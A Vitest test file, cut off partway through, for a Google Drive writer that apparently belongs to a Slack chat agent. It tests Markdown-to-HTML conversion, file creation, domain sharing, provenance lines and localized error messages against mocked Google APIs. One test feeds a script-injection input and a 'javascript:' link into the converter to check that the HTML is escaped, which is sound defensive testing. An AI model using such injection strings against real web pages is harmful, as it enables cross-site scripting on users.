import { describe, expect, it, vi } from "vitest";
import { DocumentWriteError } from "../documents/types";
import type { Locale } from "../i18n/locale";
import { ReferenceReadError } from "../references/types";
import type { ChatUser } from "../types";
import { GoogleDriveFileWriter, markdownToHtml } from "./writer";

const alice: ChatUser = { platform: "slack", userId: "U0ALICE" };
const bob: ChatUser = { platform: "slack", userId: "U0BOB" };

interface Call {
	url: URL;
	method: string;
	authorization: string | null;
	contentType: string | null;
	body: string;
}

type Handler = (call: Call) => unknown;

/**
 * Drive, Sheets and Slides APIs that answer each `<host><path>` with its handler and record the requests.
 * Alice has linked the Google account `alice@example.com` with the token `ya29.alice`; Bob has not. Unless a
 * handler says otherwise, Drive grants every permission asked for.
 */
function fakeGoogle(overrides: Record<string, Handler>, locale: Locale = "ja") {
	const handlers: Record<string, Handler> = {
		[ABOUT]: () => ({ user: { emailAddress: "alice@example.com" } }),
		...overrides,
	};
	const calls: Call[] = [];
	const fetcher = (async (input: RequestInfo | URL, init?: RequestInit) => {
		const headers = new Headers(init?.headers);
		const call: Call = {
			url: new URL(String(input)),
			method: init?.method ?? "GET",
			authorization: headers.get("Authorization"),
			contentType: headers.get("Content-Type"),
			body: String(init?.body ?? ""),
		};
		calls.push(call);
		const path = `${call.url.hostname}${call.url.pathname}`;
		const handler =
			handlers[path] ??
			(PERMISSIONS.test(path) ? () => ({ id: "P1" }) : undefined);
		if (handler === undefined) {
			const error = { code: 404, errors: [{ reason: "notFound" }] };
			return Response.json({ error }, { status: 404 });
		}
		const body = handler(call);
		return body instanceof Response ? body : Response.json(body);
	}) as typeof fetch;
	const tokens = {
		accessToken: vi.fn(async (user: ChatUser) =>
			user.userId === alice.userId ? "ya29.alice" : null,
		),
	};
	return {
		calls,
		tokens,
		writer: new GoogleDriveFileWriter({
			tokens,
			fetch: fetcher,
			locale: () => locale,
		}),
	};
}

const DRIVE_UPLOAD = "www.googleapis.com/upload/drive/v3/files";
const ABOUT = "www.googleapis.com/drive/v3/about";
const PERMISSIONS =
	/^www\.googleapis\.com\/drive\/v3\/files\/[^/]+\/permissions$/;

/** The calls that share the file `id` with example.com, after its creation. */
const shareCalls = (id: string) => [
	"https://www.googleapis.com/drive/v3/about?fields=user%28emailAddress%29",
	`https://www.googleapis.com/drive/v3/files/${id}/permissions?fields=id`,
];
const SHEETS = "sheets.googleapis.com/v4/spreadsheets";
const SLIDES = "slides.googleapis.com/v1/presentations";

/** A Google error in Drive's style, with the reason in `errors`. */
const googleError = (status: number, reason: string) => () => {
	const error = { code: status, errors: [{ reason }] };
	return Response.json({ error }, { status });
};

/** A Google error in the `ErrorInfo` style, with the reason in `details`. */
const errorInfo = (status: number, reason: string) => () => {
	const error = { code: status, details: [{ reason }] };
	return Response.json({ error }, { status });
};

const disabledMessage = (api: string) =>
	`Google Cloud のプロジェクトで ${api} が有効になっていないため、ファイルを作れません。管理者に ${api} を有効にしてもらってください`;

/** Splits a `multipart/related` body into its parts' headers and content. */
function multipartParts(call: Call): { headers: string; content: string }[] {
	const boundary = /boundary=(.+)$/.exec(call.contentType ?? "")?.[1];
	expect(boundary).toBeDefined();
	const [, ...parts] = call.body.split(`--${boundary}`);
	expect(parts.pop()).toBe("--\r\n");
	return parts.map((part) => {
		const [headers, ...content] = part.replace(/^\r\n/, "").split("\r\n\r\n");
		return { headers, content: content.join("\r\n\r\n").replace(/\r\n$/, "") };
	});
}

describe("markdownToHtml", () => {
	const body = (markdown: string) =>
		/<body>(.*)<\/body>/s.exec(markdownToHtml(markdown, "t"))?.[1];

	it("見出し・段落・強調・リンクを HTML にする", () => {
		const markdown =
			"# 目的\n\n**太字**と*斜体*と~~取り消し~~、`code` と [仕様](https://example.com/a?b=1&c=2)\n次の行";

		expect(body(markdown)).toBe(
			'<h1>目的</h1><p><b>太字</b>と<i>斜体</i>と<s>取り消し</s>、<code>code</code> と <a href="https://example.com/a?b=1&amp;c=2">仕様</a><br>次の行</p>',
		);
	});

	it("番号・入れ子・チェックボックスのリストを HTML にする", () => {
		expect(body("3. 一\n4. 二\n   - [x] 済み\n   - [ ] 未")).toBe(
			'<ol start="3"><li>一</li><li>二<ul><li>☑ 済み</li><li>☐ 未</li></ul></li></ol>',
		);
	});

	it("表・コード・引用・区切り線を HTML にする", () => {
		const markdown = [
			"| 名前 | 数 |",
			"| :-- | --: |",
			"| a | 1 |",
			"",
			"```ts",
			"if (a < b) {}",
			"```",
			"",
			"> 引用",
			"",
			"---",
		].join("\n");
		const cell = "border:1px solid #000;padding:4px";

		expect(body(markdown)).toBe(
			[
				'<table style="border-collapse:collapse"><thead><tr>',
				`<th style="${cell};text-align:left">名前</th>`,
				`<th style="${cell};text-align:right">数</th>`,
				"</tr></thead><tbody><tr>",
				`<td style="${cell};text-align:left">a</td>`,
				`<td style="${cell};text-align:right">1</td>`,
				"</tr></tbody></table>",
				"<pre><code>if (a &lt; b) {}</code></pre>",
				"<blockquote><p>引用</p></blockquote>",
				"<hr>",
			].join(""),
		);
	});

	it("HTML は文字としてエスケープし、http・https・mailto 以外のリンクは文字だけにする", () => {
		const markdown = '<script>alert("x")</script> [押す](javascript:alert(1))';

		expect(body(markdown)).toBe(
			"<p>&lt;script&gt;alert(&quot;x&quot;)&lt;/script&gt; 押す</p>",
		);
	});

	it("タイトルを head に入れて HTML 文書にする", () => {
		expect(markdownToHtml("本文", "A & B")).toBe(
			'<!DOCTYPE html><html><head><meta charset="utf-8"><title>A &amp; B</title></head><body><p>本文</p></body></html>',
		);
	});
});

describe("GoogleDriveFileWriter.createDocument", () => {
	it("Markdown を HTML にして Drive の multipart upload で Docs に変換して作る", async () => {
		const { writer, calls, tokens } = fakeGoogle({
			[DRIVE_UPLOAD]: () => ({
				id: "DOC1",
				name: "議事録",
				webViewLink:
					"https://docs.google.com/document/d/DOC1/edit?usp=drivesdk",
			}),
		});
		const markdown = "# 決めたこと\n\n- 来週出す";

		const created = await writer.createDocument(
			{ title: "議事録", markdown },
			alice,
		);

		expect(created).toEqual({
			title: "議事録",
			url: "https://docs.google.com/document/d/DOC1/edit?usp=drivesdk",
			sharedDomain: "example.com",
		});
		expect(tokens.accessToken).toHaveBeenCalledWith(alice);
		expect(calls.slice(1).map((call) => call.url.href)).toEqual(
			shareCalls("DOC1"),
		);
		const [call] = calls;
		expect(call.method).toBe("POST");
		expect(call.authorization).toBe("Bearer ya29.alice");
		expect(call.contentType).toMatch(/^multipart\/related; boundary=/);
		expect(Object.fromEntries(call.url.searchParams)).toEqual({
			uploadType: "multipart",
			fields: "id,name,webViewLink",
		});
		const [metadata, media] = multipartParts(call);
		expect(metadata.headers).toBe(
			"Content-Type: application/json; charset=UTF-8",
		);
		expect(JSON.parse(metadata.content)).toEqual({
			name: "議事録",
			mimeType: "application/vnd.google-apps.document",
		});
		expect(media.headers).toBe("Content-Type: text/html; charset=UTF-8");
		expect(media.content).toBe(markdownToHtml(markdown, "議事録"));
		expect(media.content).toContain(
			"<h1>決めたこと</h1><ul><li>来週出す</li></ul>",
		);
	});

	it("webViewLink が無ければ ID から URL を作る", async () => {
		const { writer } = fakeGoogle({
			[DRIVE_UPLOAD]: () => ({ id: "DOC2", name: "メモ" }),
		});

		const created = await writer.createDocument(
			{ title: "メモ", markdown: "x" },
			alice,
		);

		expect(created).toEqual({
			title: "メモ",
			url: "https://docs.google.com/document/d/DOC2/edit",
			sharedDomain: "example.com",
		});
	});
});

describe("GoogleDriveFileWriter.createSpreadsheet", () => {
	it("シートを作ってから各シートの行を USER_ENTERED で書く", async () => {
		const { writer, calls } = fakeGoogle({
			[SHEETS]: () => ({
				spreadsheetId: "SHEET1",
				spreadsheetUrl: "https://docs.google.com/spreadsheets/d/SHEET1/edit",
				properties: { title: "売上" },
				sheets: [
					{ properties: { title: "2026" } },
					{ properties: { title: "空" } },
					{ properties: { title: "Bob's" } },
				],
			}),
			[`${SHEETS}/SHEET1/values:batchUpdate`]: () => ({
				spreadsheetId: "SHEET1",
			}),
		});
		const wide = Array.from({ length: 30 }, (_, i) => String(i));
		const header = ["月", "金額"];
		const january = ["1月", "=SUM(1,2)"];

		const created = await writer.createSpreadsheet(
			{
				title: "売上",
				sheets: [
					{ title: "2026", rows: [header, january] },
					{ title: "空", rows: [] },
					{ title: "Bob's", rows: [wide] },
				],
			},
			alice,
		);

		expect(created).toEqual({
			title: "売上",
			url: "https://docs.google.com/spreadsheets/d/SHEET1/edit",
			sharedDomain: "example.com",
		});
		expect(calls.map((call) => call.url.href)).toEqual([
			"https://sheets.googleapis.com/v4/spreadsheets",
			"https://sheets.googleapis.com/v4/spreadsheets/SHEET1/values:batchUpdate",
			...shareCalls("SHEET1"),
		]);
		for (const call of calls.slice(0, 2)) {
			expect(call.method).toBe("POST");
			expect(call.authorization).toBe("Bearer ya29.alice");
			expect(call.contentType).toBe("application/json; charset=UTF-8");
		}
		const sheet = (title: string, index: number, columnCount: number) => ({
			properties: {
				title,
				index,
				gridProperties: { rowCount: 1000, columnCount },
			},
		});
		expect(JSON.parse(calls[0].body)).toEqual({
			properties: { title: "売上" },
			sheets: [sheet("2026", 0, 26), sheet("空", 1, 26), sheet("Bob's", 2, 30)],
		});
		expect(JSON.parse(calls[1].body)).toEqual({
			valueInputOption: "USER_ENTERED",
			data: [
				{
					range: "'2026'!A1",
					majorDimension: "ROWS",
					values: [header, january],
				},
				{ range: "'Bob''s'!A1", majorDimension: "ROWS", values: [wide] },
			],
		});
	});

	it("書く行が無ければシートを作るだけにする", async () => {
		const { writer, calls } = fakeGoogle({
			[SHEETS]: () => ({
				spreadsheetId: "SHEET2",
				properties: { title: "空" },
			}),
		});

		const created = await writer.createSpreadsheet(
			{ title: "空", sheets: [{ title: "Sheet1", rows: [] }] },
			alice,
		);

		expect(created.url).toBe(
			"https://docs.google.com/spreadsheets/d/SHEET2/edit",
		);
		expect(calls.map((call) => call.url.href)).toEqual([
			"https://sheets.googleapis.com/v4/spreadsheets",
			...shareCalls("SHEET2"),
		]);
	});

	it("行を書けなければ、残ったファイルの URL も添えて理由を返す", async () => {
		const { writer } = fakeGoogle({
			[SHEETS]: () => ({
				spreadsheetId: "SHEET3",
				spreadsheetUrl: "https://docs.google.com/spreadsheets/d/SHEET3/edit",
				properties: { title: "売上" },
				sheets: [{ properties: { title: "a" } }],
			}),
			[`${SHEETS}/SHEET3/values:batchUpdate`]: googleError(503, "backendError"),
		});

		const creating = writer.createSpreadsheet(
			{ title: "売上", sheets: [{ title: "a", rows: [["1"]] }] },
			alice,
		);

		await expect(creating).rejects.toThrow(DocumentWriteError);
		await expect(creating).rejects.toThrow(
			[
				"ファイルは作りましたが、中身を書き込めませんでした。",
				"Google でエラーが起きたため、ファイルを作れませんでした（503: backendError）。しばらくしてからやり直してください",
				"\n中身の無いファイルがあなたのドライブに残っています: 売上",
				"\nhttps://docs.google.com/spreadsheets/d/SHEET3/edit",
			].join(""),
		);
	});
});

describe("GoogleDriveFileWriter.createPresentation", () => {
	it("最初の空のスライドを消し、TITLE_AND_BODY のスライドを足して文字を入れる", async () => {
		const { writer, calls } = fakeGoogle({
			[SLIDES]: () => ({
				presentationId: "PRES1",
				title: "ロードマップ",
				slides: [{ objectId: "p" }],
			}),
			[`${SLIDES}/PRES1:batchUpdate`]: () => ({ presentationId: "PRES1" }),
		});

		const created = await writer.createPresentation(
			{
				title: "ロードマップ",
				slides: [
					{ title: "Q1", body: "通知\n検索" },
					{ title: "Q2", body: "" },
				],
			},
			alice,
		);

		expect(created).toEqual({
			title: "ロードマップ",
			url: "https://docs.google.com/presentation/d/PRES1/edit",
			sharedDomain: "example.com",
		});
		expect(calls.map((call) => call.url.href)).toEqual([
			"https://slides.googleapis.com/v1/presentations",
			"https://slides.googleapis.com/v1/presentations/PRES1:batchUpdate",
			...shareCalls("PRES1"),
		]);
		for (const call of calls.slice(0, 2)) {
			expect(call.method).toBe("POST");
			expect(call.authorization).toBe("Bearer ya29.alice");
			expect(call.contentType).toBe("application/json; charset=UTF-8");
		}
		expect(JSON.parse(calls[0].body)).toEqual({ title: "ロードマップ" });
		const slide = (index: number) => ({
			createSlide: {
				objectId: `agent_slide_${index}`,
				insertionIndex: index,
				slideLayoutReference: { predefinedLayout: "TITLE_AND_BODY" },
				placeholderIdMappings: [
					{
						layoutPlaceholder: { type: "TITLE", index: 0 },
						objectId: `agent_slide_${index}_title`,
					},
					{
						layoutPlaceholder: { type: "BODY", index: 0 },
						objectId: `agent_slide_${index}_body`,
					},
				],
			},
		});
		const text = (objectId: string, value: string) => ({
			insertText: { objectId, insertionIndex: 0, text: value },
		});
		expect(JSON.parse(calls[1].body)).toEqual({
			requests: [
				{ deleteObject: { objectId: "p" } },
				slide(0),
				text("agent_slide_0_title", "Q1"),
				text("agent_slide_0_body", "通知\n検索"),
				slide(1),
				text("agent_slide_1_title", "Q2"),
			],
		});
	});
});

describe("GoogleDriveFileWriter の組織への共有", () => {
	const created = { id: "DOC1", name: "a" };

	it("アカウントのドメインの人がリンクで閲覧できるようにし、検索には出さない", async () => {
		const { writer, calls } = fakeGoogle({ [DRIVE_UPLOAD]: () => created });

		await writer.createDocument({ title: "a", markdown: "b" }, alice);

		const [, about, permission] = calls;
		expect(about.method).toBe("GET");
		expect(about.authorization).toBe("Bearer ya29.alice");
		expect(permission.method).toBe("POST");
		expect(permission.authorization).toBe("Bearer ya29.alice");
		expect(JSON.parse(permission.body)).toEqual({
			type: "domain",
			role: "reader",
			domain: "example.com",
			allowFileDiscovery: false,
		});
	});

	it("個人の Google アカウントなら共有しない", async () => {
		const { writer, calls } = fakeGoogle({
			[DRIVE_UPLOAD]: () => created,
			[ABOUT]: () => ({ user: { emailAddress: "Alice@Gmail.com" } }),
		});

		const file = await writer.createDocument(
			{ title: "a", markdown: "b" },
			alice,
		);

		expect(file.sharedDomain).toBeNull();
		expect(calls).toHaveLength(2);
	});

	it.each([
		["アカウントを読めない", { [ABOUT]: googleError(500, "backendError") }],
		[
			"組織が共有を禁じている",
			{
				"www.googleapis.com/drive/v3/files/DOC1/permissions": googleError(
					403,
					"publishOutNotPermitted",
				),
			},
		],
	])("%s なら共有せずにファイルを返す", async (_, overrides) => {
		const { writer } = fakeGoogle({
			[DRIVE_UPLOAD]: () => created,
			...overrides,
		});

		const file = await writer.createDocument(
			{ title: "a", markdown: "b" },
			alice,
		);

		expect(file).toEqual({
			title: "a",
			url: "https://docs.google.com/document/d/DOC1/edit",
			sharedDomain: null,
		});
	});
});

describe("GoogleDriveFileWriter の失敗", () => {
	it("紐付けていない利用者には連携を促し、API を呼ばない", async () => {
		const { writer, calls } = fakeGoogle({});

		const creating = writer.createDocument({ title: "a", markdown: "b" }, bob);

		await expect(creating).rejects.toThrow(DocumentWriteError);
		await expect(creating).rejects.toThrow(
			"Google にファイルを作るには、先に「Google と連携して」と頼んで Google アカウントを紐付けてください",
		);
		expect(calls).toHaveLength(0);
	});

	it("token を得られなければ ReferenceReadError をそのまま投げる", async () => {
		const failure = new ReferenceReadError("紐付けが切れました");
		const writer = new GoogleDriveFileWriter({
			tokens: { accessToken: async () => Promise.reject(failure) },
			fetch: (async () => {
				throw new Error("must not be called");
			}) as typeof fetch,
			locale: () => "ja",
		});

		const creating = writer.createSpreadsheet(
			{ title: "a", sheets: [] },
			alice,
		);

		await expect(creating).rejects.toBe(failure);
	});

	const SCOPE_MESSAGE =
		"Google にファイルを作る権限がありません。もう一度「Google と連携して」と頼み、ファイルの作成も許可してください";

	it.each([
		[
			"scope 不足（403 insufficientPermissions）",
			googleError(403, "insufficientPermissions"),
			SCOPE_MESSAGE,
		],
		[
			"scope 不足（ACCESS_TOKEN_SCOPE_INSUFFICIENT）",
			errorInfo(403, "ACCESS_TOKEN_SCOPE_INSUFFICIENT"),
			SCOPE_MESSAGE,
		],
		[
			"API 無効",
			googleError(403, "accessNotConfigured"),
			disabledMessage("Drive API"),
		],
		[
			"401",
			googleError(401, "authError"),
			"Google の認証が通りませんでした。もう一度「Google と連携して」と頼んで Google アカウントを紐付け直してください",
		],
		[
			"レート制限",
			googleError(403, "userRateLimitExceeded"),
			"Google の API の呼び出し回数の上限に達しました。しばらくしてからやり直してください",
		],
		[
			"容量不足",
			googleError(403, "storageQuotaExceeded"),
			"Google ドライブの保存容量が足りないため、ファイルを作れません。ドライブの空きを作ってからやり直してください",
		],
		[
			"5xx",
			googleError(500, "backendError"),
			"Google でエラーが起きたため、ファイルを作れませんでした（500: backendError）。しばらくしてからやり直してください",
		],
		[
			"400",
			googleError(400, "badRequest"),
			"Google がファイルの作成を受け付けませんでした（400: badRequest）",
		],
	])("ドキュメントの作成で %s", async (_, answer, message) => {
		const { writer } = fakeGoogle({ [DRIVE_UPLOAD]: answer });

		const creating = writer.createDocument(
			{ title: "a", markdown: "b" },
			alice,
		);

		await expect(creating).rejects.toThrow(DocumentWriteError);
		await expect(creating).rejects.toThrow(message);
	});

	it("Sheets API・Slides API が無効なら、その API を有効にしてもらう", async () => {
		const disabled = errorInfo(403, "SERVICE_DISABLED");
		const { writer } = fakeGoogle({ [SHEETS]: disabled, [SLIDES]: disabled });

		const sheet = writer.createSpreadsheet({ title: "a", sheets: [] }, alice);
		await expect(sheet).rejects.toThrow(disabledMessage("Sheets API"));
		const slides = writer.createPresentation({ title: "a", slides: [] }, alice);
		await expect(slides).rejects.toThrow(disabledMessage("Slides API"));
	});

	it("接続できなければそう返す", async () => {
		const writer = new GoogleDriveFileWriter({
			tokens: { accessToken: async () => "ya29.alice" },
			fetch: (async () => {
				throw new TypeError("network down");
			}) as typeof fetch,
			locale: () => "ja",
		});

		const creating = writer.createPresentation(
			{ title: "a", slides: [] },
			alice,
		);

		await expect(creating).rejects.toThrow(
			"Google に接続できませんでした。しばらくしてからやり直してください",
		);
	});

	it("英語のスレッドでは理由を英語で返す", async () => {
		vi.spyOn(console, "warn").mockImplementation(() => {});
		const { writer } = fakeGoogle(
			{
				[DRIVE_UPLOAD]: googleError(400, "badRequest"),
				[SHEETS]: errorInfo(403, "SERVICE_DISABLED"),
				[SLIDES]: () => ({ presentationId: "PRES1", slides: [] }),
				[`${SLIDES}/PRES1:batchUpdate`]: googleError(
					403,
					"storageQuotaExceeded",
				),
			},
			"en",
		);

		await expect(
			writer.createDocument({ title: "a", markdown: "b" }, bob),
		).rejects.toThrow(
			new DocumentWriteError(
				'To create files on Google, first ask to "connect Google" and link your Google account',
			),
		);
		await expect(
			writer.createDocument({ title: "a", markdown: "b" }, alice),
		).rejects.toThrow(
			new DocumentWriteError(
				"Google didn't accept the request to create the file (400: badRequest)",
			),
		);
		await expect(
			writer.createSpreadsheet({ title: "a", sheets: [] }, alice),
		).rejects.toThrow(
			new DocumentWriteError(
				"The Sheets API isn't enabled in the Google Cloud project, so the file can't be created. Ask an administrator to enable the Sheets API",
			),
		);
		await expect(
			writer.createPresentation(
				{ title: "Plan", slides: [{ title: "Goal", body: "Ship" }] },
				alice,
			),
		).rejects.toThrow(
			new DocumentWriteError(
				"The file was created, but its content couldn't be written. Your Google Drive is out of storage, so the file can't be created. Free up space on Drive and try again\nAn empty file was left in your Drive: Plan\nhttps://docs.google.com/presentation/d/PRES1/edit",
			),
		);
	});
});

const THREAD_URL = "https://slack.com/archives/C0DEV/p1700000000000100";
const DOCS = "docs.googleapis.com/v1/documents";
const DRIVE_FILE = "www.googleapis.com/drive/v3/files";

describe("GoogleDriveFileWriter の出所の行", () => {
	it("ドキュメントの本文の先頭に、agent が作成・依頼者・元スレッドのリンクを入れる", async () => {
		const { writer, calls } = fakeGoogle({
			[DRIVE_UPLOAD]: () => ({ id: "DOC1", name: "議事録" }),
		});

		await writer.createDocument({ title: "議事録", markdown: "本文" }, alice, {
			requesterName: "alice-gh",
			threadUrl: THREAD_URL,
		});

		const [, media] = multipartParts(calls[0]);
		expect(media.content).toContain(
			`<body><p><i>agent が作成 · 依頼: alice-gh · <a href="${THREAD_URL}">元スレッド</a></i></p><p>本文</p></body>`,
		);
		expect(calls.slice(1).map((call) => call.url.href)).toEqual(
			shareCalls("DOC1"),
		);
	});

	it("名前が分からなければ、先に読んだ Google アカウントのアドレスで書き、共有ではそれを使い回す", async () => {
		const { writer, calls } = fakeGoogle({
			[DRIVE_UPLOAD]: () => ({ id: "DOC1", name: "議事録" }),
		});

		const created = await writer.createDocument(
			{ title: "議事録", markdown: "本文" },
			alice,
			{ requesterName: null, threadUrl: null },
		);

		expect(created.sharedDomain).toBe("example.com");
		expect(calls.map((call) => call.url.pathname)).toEqual([
			"/drive/v3/about",
			"/upload/drive/v3/files",
			"/drive/v3/files/DOC1/permissions",
		]);
		const [, media] = multipartParts(calls[1]);
		expect(media.content).toContain(
			"<body><p><i>agent が作成 · 依頼: alice@example.com</i></p>",
		);
	});

	it("スプレッドシートとスライドは Drive の説明欄に入れる", async () => {
		const { writer, calls } = fakeGoogle({
			[SHEETS]: () => ({ spreadsheetId: "SHEET1" }),
			[SLIDES]: () => ({ presentationId: "PRES1" }),
			[`${DRIVE_FILE}/SHEET1`]: () => ({ id: "SHEET1" }),
			[`${DRIVE_FILE}/PRES1`]: () => ({ id: "PRES1" }),
		});
		const origin = { requesterName: "alice-gh", threadUrl: THREAD_URL };

		await writer.createSpreadsheet(
			{ title: "売上", sheets: [{ title: "a", rows: [] }] },
			alice,
			origin,
		);
		await writer.createPresentation({ title: "計画", slides: [] }, alice, {
			requesterName: null,
			threadUrl: THREAD_URL,
		});

		const describes = calls.filter((call) => call.method === "PATCH");
		expect(describes.map((call) => call.url.pathname)).toEqual([
			"/drive/v3/files/SHEET1",
			"/drive/v3/files/PRES1",
		]);
		expect(describes.map((call) => JSON.parse(call.body))).toEqual([
			{
				description: `agent が作成 · 依頼: alice-gh · 元スレッド: ${THREAD_URL}`,
			},
			{
				description: `agent が作成 · 依頼: alice@example.com · 元スレッド: ${THREAD_URL}`,
			},
		]);
		expect(
			calls
				.filter((call) => call.url.pathname === "/drive/v3/about")
				.map((call) => call.method),
		).toEqual(["GET", "GET"]);
	});

	it("説明欄を書けなくてもファイルは作れたことにする", async () => {
		vi.spyOn(console, "warn").mockImplementation(() => {});
		const { writer } = fakeGoogle({
			[SHEETS]: () => ({ spreadsheetId: "SHEET1" }),
			[`${DRIVE_FILE}/SHEET1`]: googleError(403, "insufficientPermissions"),
		});

		const created = await writer.createSpreadsheet(
			{ title: "売上", sheets: [] },
			alice,
			{ requesterName: "alice-gh", threadUrl: THREAD_URL },
		);

		expect(created).toEqual({
			title: "売上",
			url: "https://docs.google.com/spreadsheets/d/SHEET1/edit",
			sharedDomain: "example.com",
		});
	});
});

describe("GoogleDriveFileWriter.appendDocument", () => {
	const url = "https://docs.google.com/document/d/DOC9/edit?tab=t.0";
	const origin = { requesterName: "alice-gh", threadUrl: THREAD_URL };
	const document =
		(extra: Record<string, unknown> = {}) =>
		() => ({
			title: "設計メモ",
			revisionId: "rev-1",
			body: { content: [{ endIndex: 1 }, { startIndex: 1, endIndex: 7 }] },
			...extra,
		});

	it("本文を読んでから、末尾に出所の行と本文を足す batchUpdate を送る", async () => {
		const { writer, calls } = fakeGoogle({
			[`${DOCS}/DOC9`]: document(),
			[`${DOCS}/DOC9:batchUpdate`]: () => ({ documentId: "DOC9" }),
		});

		const appended = await writer.appendDocument(
			{ documentUrl: url, markdown: "## 決定\n\n- **A** にする" },
			alice,
			origin,
		);

		expect(appended).toEqual({
			title: "設計メモ",
			url: "https://docs.google.com/document/d/DOC9/edit",
		});
		expect(calls.map((call) => `${call.method} ${call.url.pathname}`)).toEqual([
			"GET /v1/documents/DOC9",
			"POST /v1/documents/DOC9:batchUpdate",
		]);
		expect(calls[0].url.searchParams.get("fields")).toBe(
			"title,revisionId,body(content(startIndex,endIndex))",
		);
		const { requests, writeControl } = JSON.parse(calls[1].body);
		expect(writeControl).toEqual({ targetRevisionId: "rev-1" });
		const head = "agent が追記 · 依頼: alice-gh · ";
		const line = `${head}元スレッド`;
		expect(requests[0]).toEqual({
			insertText: {
				location: { index: 6 },
				text: `\n${line}\n決定\nA にする`,
			},
		});
		const start = 7;
		const end = start + `${line}\n決定\nA にする`.length;
		const range = (from: number, to: number) => ({
			startIndex: start + from,
			endIndex: start + to,
		});
		expect(requests).toContainEqual({
			updateTextStyle: {
				range: range(0, head.length),
				textStyle: { italic: true },
				fields: "italic",
			},
		});
		expect(requests).toContainEqual({
			updateTextStyle: {
				range: range(head.length, line.length),
				textStyle: { italic: true, link: { url: THREAD_URL } },
				fields: "italic,link",
			},
		});
		expect(requests).toContainEqual({
			updateParagraphStyle: {
				range: range(line.length + 1, line.length + 4),
				paragraphStyle: { namedStyleType: "HEADING_2" },
				fields: "namedStyleType",
			},
		});
		expect(requests).toContainEqual({
			updateTextStyle: {
				range: range(line.length + 4, line.length + 5),
				textStyle: { bold: true },
				fields: "bold",
			},
		});
		expect(requests.at(-1)).toEqual({
			createParagraphBullets: {
				range: { startIndex: end - "A にする".length, endIndex: end + 1 },
				bulletPreset: "BULLET_DISC_CIRCLE_SQUARE",
			},
		});
	});

	it("Drive のリンクも受け付け、スプレッドシートやスライド、リンクでないもの、空の本文は断る", async () => {
		const { writer, calls } = fakeGoogle({
			[`${DOCS}/DOC9`]: document(),
			[`${DOCS}/DOC9:batchUpdate`]: () => ({}),
		});

		await writer.appendDocument(
			{ documentUrl: "https://drive.google.com/open?id=DOC9", markdown: "x" },
			alice,
			origin,
		);
		expect(calls).toHaveLength(2);

		const refused = async (documentUrl: string, markdown = "x") =>
			writer.appendDocument({ documentUrl, markdown }, alice, origin).then(
				() => "resolved",
				(error: Error) => error.message,
			);
		expect(
			await refused("https://docs.google.com/spreadsheets/d/S1/edit"),
		).toBe(
			"文章を追記できるのは Google ドキュメントだけです。スプレッドシートには行の追加を頼んでください。スライドには追記できません",
		);
		expect(await refused("https://example.com/doc")).toBe(
			"追記する Google ドキュメントのリンク（https://docs.google.com/document/d/...）を渡してください",
		);
		expect(await refused("議事録")).toBe(
			"議事録 は URL として読めません。追記する Google ドキュメントのリンクを渡してください",
		);
		expect(await refused(url, "\n")).toBe("追記する内容が空です");
		expect(calls).toHaveLength(2);
	});

	it("documents の許可が無ければ、連携をやり直して編集も許可するよう返す", async () => {
		vi.spyOn(console, "warn").mockImplementation(() => {});
		const { writer } = fakeGoogle({
			[`${DOCS}/DOC9`]: errorInfo(403, "ACCESS_TOKEN_SCOPE_INSUFFICIENT"),
		});

		await expect(
			writer.appendDocument({ documentUrl: url, markdown: "x" }, alice, origin),
		).rejects.toThrow(
			new DocumentWriteError(
				"Google ドキュメントに追記する権限がありません。もう一度「Google と連携して」と頼み、ドキュメントの編集も許可してください",
			),
		);
	});

	it("見つからないか編集できない・Docs API が無効・連携していない、をそれぞれ返す", async () => {
		vi.spyOn(console, "warn").mockImplementation(() => {});
		const { writer } = fakeGoogle({
			[`${DOCS}/DOC9`]: document(),
			[`${DOCS}/DOC9:batchUpdate`]: googleError(403, "forbidden"),
			[`${DOCS}/OFF`]: errorInfo(403, "SERVICE_DISABLED"),
		});
		const append = (id: string, user = alice) =>
			writer.appendDocument(
				{
					documentUrl: `https://docs.google.com/document/d/${id}/edit`,
					markdown: "x",
				},
				user,
				origin,
			);

		await expect(append("DOC9")).rejects.toThrow(
			"その Google ドキュメントが見つからないか、あなたのアカウントに編集する権限がありません（403: forbidden）",
		);
		await expect(append("OFF")).rejects.toThrow(
			"Google Cloud のプロジェクトで Docs API が有効になっていないため、ドキュメントに追記できません。管理者に Docs API を有効にしてもらってください",
		);
		await expect(append("DOC9", bob)).rejects.toThrow(
			"Google にファイルを作るには、先に「Google と連携して」と頼んで Google アカウントを紐付けてください",
		);
	});

	it("英語のスレッドでは出所の行と理由を英語にする", async () => {
		vi.spyOn(console, "warn").mockImplementation(() => {});
		const { writer, calls } = fakeGoogle(
			{
				[`${DOCS}/DOC9`]: document(),
				[`${DOCS}/DOC9:batchUpdate`]: () => ({}),
				[`${DOCS}/GONE`]: googleError(404, "notFound"),
			},
			"en",
		);

		await writer.appendDocument(
			{ documentUrl: url, markdown: "x" },
			alice,
			origin,
		);
		expect(JSON.parse(calls[1].body).requests[0].insertText.text).toBe(
			"\nAdded by agent · Requested by alice-gh · Original thread\nx",
		);
		await expect(
			writer.appendDocument(
				{
					documentUrl: "https://docs.google.com/document/d/GONE/edit",
					markdown: "x",
				},
				alice,
				origin,
			),
		).rejects.toThrow(
			"The Google Docs file wasn't found, or your account can't edit it (404: notFound)",
		);
	});
});

describe("GoogleDriveFileWriter.appendRows", () => {
	const FILE = `${SHEETS}/S1`;
	const url = "https://docs.google.com/spreadsheets/d/S1/edit?gid=7#gid=7";
	const origin = { requesterName: "alice-gh", threadUrl: THREAD_URL };
	const row = (...texts: string[]) => ({
		values: texts.map((text) => (text === "" ? {} : { formattedValue: text })),
	});
	const yen = { type: "CURRENCY", pattern: "¥#,##0" };
	const tab = (sheetId: number, title: string, extra = {}) => ({
		properties: {
			sheetId,
			title,
			sheetType: "GRID",
			gridProperties: { rowCount: 1000 },
			...extra,
		},
	});
	const spreadsheet =
		(
			rowData: unknown[],
			sheets: unknown[] = [tab(0, "メモ"), tab(7, "問い合わせ")],
		): Handler =>
		(call) =>
			call.url.searchParams.has("ranges")
				? { sheets: [{ data: [{ rowData }] }] }
				: { properties: { title: "管理表" }, sheets };
	const table = [
		row("問い合わせの管理"),
		row(),
		row("", "受付日", "件名", "金額", "電話", "元スレッド"),
		{
			values: [
				{},
				{},
				{},
				{ userEnteredFormat: { numberFormat: yen } },
				{ userEnteredFormat: { numberFormat: { type: "TEXT" } } },
			],
		},
	];
	const append = (
		writer: GoogleDriveFileWriter,
		rows: Record<string, string>[],
		options: { link?: string; sheetTitle?: string; user?: ChatUser } = {},
	) =>
		writer.appendRows(
			{
